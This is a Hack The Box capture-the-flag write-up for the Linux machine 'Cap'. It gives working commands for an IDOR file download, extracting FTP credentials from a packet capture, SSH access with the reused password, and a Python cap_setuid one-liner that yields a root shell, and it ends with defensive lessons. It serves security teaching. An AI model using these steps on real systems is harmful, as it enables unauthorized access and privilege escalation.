# Hack The Box — Cap Write-up

> **Machine:** Cap  
> **Platform:** Hack The Box  
> **Operating System:** Linux  
> **Difficulty:** Easy  
> **Target:** `10.129.x.x`

## Overview

Cap is an easy Linux machine that demonstrates a realistic attack chain:

1. Enumerate the exposed services.
2. Discover a web dashboard capable of creating network captures.
3. Abuse an Insecure Direct Object Reference (IDOR) to access another user's PCAP.
4. Extract plaintext FTP credentials from the capture.
5. Reuse those credentials to obtain an SSH shell.
6. Abuse a Linux capability assigned to Python to become root.

## Reconnaissance

I started with a full TCP port scan:

```bash
nmap -p- --min-rate=1000 -Pn -T4 10.129.x.x
```

The scan revealed three open ports:

```text
21/tcp  open  ftp
22/tcp  open  ssh
80/tcp  open  http
```

I then ran the default scripts and version detection against the discovered ports:

```bash
nmap -p21,22,80 -Pn -sC -sV 10.129.x.x
```

The results showed:

- **FTP** on port 21
- **SSH** on port 22
- A **Gunicorn-powered HTTP server** on port 80

## FTP Enumeration

I first checked whether FTP allowed anonymous access:

```bash
ftp 10.129.x.x
```

Anonymous login was not permitted, so I moved on to the web server.

## Web Enumeration

Opening `http://10.129.x.x` displayed a security dashboard. The navigation menu contained several interesting functions:

- Dashboard
- Security Snapshot
- IP Config
- Network Status

The IP Config and Network Status pages appeared to execute system commands and display their output. More importantly, the **Security Snapshot** feature created a short packet capture and provided a download link.

I visited:

```text
http://10.129.x.x/capture
```

After starting a capture, the application redirected to a URL using this format:

```text
/data/<id>
```

For example:

```text
/data/1
```

The numeric identifier looked predictable and appeared to increase for every capture.

## Exploiting the IDOR

Because the capture ID was directly exposed in the URL, I tested whether older IDs could be accessed by changing the value manually:

```text
http://10.129.x.x/data/0
```

The endpoint returned another capture. This confirmed an **Insecure Direct Object Reference (IDOR)** vulnerability: the application did not verify that the current user was authorized to access the requested capture.

The page provided a download button pointing to:

```text
/download/0
```

I downloaded the capture:

```bash
curl -o cap0.pcap http://10.129.x.x/download/0
file cap0.pcap
```

The result confirmed that it was a PCAP file:

```text
pcap capture file, microsecond ts
```

## Extracting Credentials from the PCAP

I inspected the capture with Wireshark. The traffic included FTP authentication, and FTP transmits usernames and passwords in plaintext.

The same information can be extracted from the command line with `tshark`:

```bash
tshark -r cap0.pcap \
  -Y 'ftp.request.command==USER || ftp.request.command==PASS' \
  -T fields -e ftp.request.command -e ftp.request.arg
```

The output revealed the following credentials:

```text
USER    nathan
PASS    Buck3tH4TF0RM3!
```

## SSH Foothold

The captured credentials worked for SSH, demonstrating password reuse between FTP and SSH:

```bash
ssh nathan@10.129.x.x
```

After entering the password, I received a shell as `nathan`.

I verified the account and read the user flag:

```bash
id
cat ~/user.txt
```

The user flag was present in Nathan's home directory.

## Privilege Escalation Enumeration

Next, I searched for Linux file capabilities:

```bash
getcap -r / 2>/dev/null
```

The important result was:

```text
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
```

The `cap_setuid` capability is dangerous here because it allows Python to change its process UID. Since the process can set its UID to `0`, it can become root without requiring a SUID bit.

## Exploiting `cap_setuid`

I used the capability-enabled Python binary to set the process UID to root and read the root flag:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); print(open("/root/root.txt").read())'
```

The command executed successfully and returned the root flag:

```text
cb0c9ba01fb5de8a873d83e019xxxxx
```

An interactive root shell could also be obtained with:

```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

The resulting shell can be confirmed with:

```bash
id
whoami
```

Expected output includes:

```text
uid=0(root)
root
```

## Flags

```text
User flag: obtained from /home/nathan/user.txt
Root flag: cb0c9ba01fb5de8a873d83e019xxxxx
```

## Vulnerabilities and Lessons Learned

### 1. Insecure Direct Object Reference

The application trusted a user-controlled capture ID and allowed access to other users' files. Object-level authorization should be enforced on every request, even when an identifier is difficult to guess.

### 2. Plaintext FTP Authentication

FTP exposed authentication data inside the packet capture. Encrypted protocols such as SFTP or FTPS should be used instead of plain FTP.

### 3. Credential Reuse

The FTP password was also valid for SSH. Unique credentials should be used for each service, ideally with SSH keys and password authentication disabled where possible.

### 4. Dangerous Linux Capabilities

Granting `cap_setuid` to Python allowed an unprivileged user to become root. Capabilities should be granted only when strictly necessary and reviewed regularly.

## Attack Chain Summary

```text
HTTP dashboard
    -> predictable /data/<id> endpoint
    -> IDOR access to /data/0
    -> FTP credentials in PCAP
    -> SSH as nathan
    -> Python cap_setuid
    -> root
```
